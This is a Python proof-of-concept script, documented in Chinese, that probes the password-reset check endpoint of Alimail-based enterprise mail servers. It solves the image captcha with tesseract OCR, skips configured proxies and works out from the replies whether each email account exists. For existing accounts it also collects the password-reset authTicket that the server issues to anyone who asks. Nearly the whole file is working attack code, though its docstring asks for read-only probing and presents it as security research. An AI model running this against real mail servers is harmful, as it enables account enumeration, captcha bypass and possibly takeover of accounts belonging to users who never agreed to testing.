#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Alimail 系企业邮箱 —— 匿名账号存在性 oracle + 密码重置 authTicket 匿名签发

入口: POST https://<mail-host>/rpc/v2/users/<urlencoded email>/passwordResetCheck

【前置条件】
1. 目标可达，且**必须直连**：走平台/公司代理会按 Host 分流返回代理页，造成假阴性。
   本脚本用 urllib ProxyHandler({}) 强制直连；用 curl 时加 --noproxy '*'。
2. 无需账号 / Cookie / Bearer，匿名即可。
3. 本机有 tesseract（4 位字母数字图形码，--psm 7 实测一次通过）。
4. 请求体必须是 application/json。

【判据（四维同时对上才算成立）】
  存在        200 / ~135B  {"authURL":"/v2/index?lang=en-US&authTicket=<uuid>&email=...","available":true}
  不存在      200 / ~32B   {"authURL":"","available":false}   <- 域内不存在地址与域外地址同构
  格式非法    500 / ~198B  {"detailErrorCode":"server.invalidParameter",
                            "developerMessage":"UdClient # getUserByEmail >> emailInvalid"}  <- 阳性对照
  验证码错    400          login.wrongCaptcha（回显提交的 value；OCR 只出 3 位时最常见）
  注意: 同一邮箱连续请求会各签一张**新的** authTicket（实测 3 次 3 个不同 UUID），
        所以"票据是否新鲜"不能当判据，要看 status + 长度 + available + authURL 非空这四维。

【失败时的常见原因】
  - 返回 HTML/代理页            -> 没直连（走了代理），改 --noproxy '*' / ProxyHandler({})
  - 全 available:false 但账号确实存在 -> captcha 值错被 400 挡掉却没看 status；或 email 未 urlencode
  - 500 且 developerMessage 含 emailInvalid -> 邮箱格式问题，不是接口不可用
  - 400 login.wrongCaptcha      -> captchaKey 一次性，必须重新取，不能复用

【影响上界】authTicket 能否兑换成重置表单/会话需另行验证；只做只读探测，不要提交口令/OTP。

用法:
  python3 alimail_passwordresetcheck_oracle.py https://mail.example.com postmaster@example.com a@example.com
  退出码: 0 = 至少一个账号判定存在；2 = 全部不存在/未判定
"""
import json
import os
import subprocess
import sys
import tempfile
import urllib.error
import urllib.parse
import urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
TIMEOUT = 20


def make_opener():
    # 关键: 空 ProxyHandler == 直连，绕开环境变量里的 http_proxy
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


def http(op, method, url, body=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"User-Agent": UA, "Accept": "application/json, text/plain, */*"}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with op.open(req, timeout=TIMEOUT) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # noqa: BLE001
        return -1, str(e).encode()


def get_captcha(op, base):
    """第 1 步: 取一次性图形验证码票据（scenario 必须是 authPassword）"""
    st, body = http(op, "POST", base + "/rpc/v2/authentication/captcha",
                    {"scenario": "authPassword"})
    j = json.loads(body.decode("utf-8"))
    return j["captchaKey"], base + j["captchaURL"]


def ocr_png(png):
    """第 2 步: tesseract --psm 7 识别 4 位码"""
    fd, path = tempfile.mkstemp(suffix=".png")
    os.close(fd)
    try:
        with open(path, "wb") as f:
            f.write(png)
        out = subprocess.run(
            ["tesseract", path, "stdout", "--psm", "7",
             "-c", "tessedit_char_whitelist="
                   "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"],
            capture_output=True, text=True).stdout
    finally:
        os.unlink(path)
    return "".join(ch for ch in out if ch.isalnum())


def probe(op, base, email, tries=4):
    """第 3 步: 打 passwordResetCheck，返回 (status, 长度, body_json_or_text, 尝试次数)"""
    url = base + "/rpc/v2/users/" + urllib.parse.quote(email, safe="") + "/passwordResetCheck"
    st = -1
    body = b""
    attempt = 0
    for attempt in range(1, tries + 1):
        key, img_url = get_captcha(op, base)
        s2, png = http(op, "GET", img_url)
        if s2 != 200 or not png:
            st, body = s2, png
            print("    [!] 取验证码图片失败 status=%s，重试" % s2)
            continue
        code = ocr_png(png)
        st, body = http(op, "POST", url, {"captcha": {"key": key, "value": code}})
        if st == 400:  # login.wrongCaptcha: key 一次性 + OCR 位数不足，重取重试
            print("    [~] 400 wrongCaptcha (ocr=%r)，重试 %d/%d" % (code, attempt, tries))
            continue
        break
    txt = body.decode("utf-8", "replace")
    try:
        j = json.loads(txt)
    except Exception:  # noqa: BLE001
        j = txt
    return st, len(body), j, attempt


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return 2
    base = sys.argv[1].rstrip("/")
    emails = sys.argv[2:]
    op = make_opener()
    hit = 0
    for email in emails:
        st, ln, j, _ = probe(op, base, email)
        available = isinstance(j, dict) and j.get("available") is True
        ticket = isinstance(j, dict) and bool(j.get("authURL"))
        if st == 200 and available and ticket:
            verdict = "EXISTS  (available:true + 匿名签发 authTicket)"
            hit += 1
        elif st == 200 and isinstance(j, dict) and j.get("available") is False:
            verdict = "NOT_FOUND (available:false)"
        elif st == 500:
            verdict = "INVALID_EMAIL (500, 阳性对照)"
        else:
            verdict = "UNKNOWN"
        print("%-32s STATUS=%s len=%s  %s\n    %s" % (email, st, ln, verdict,
              json.dumps(j, ensure_ascii=False)[:300] if isinstance(j, dict) else j))
    return 0 if hit else 2


if __name__ == "__main__":
    sys.exit(main())
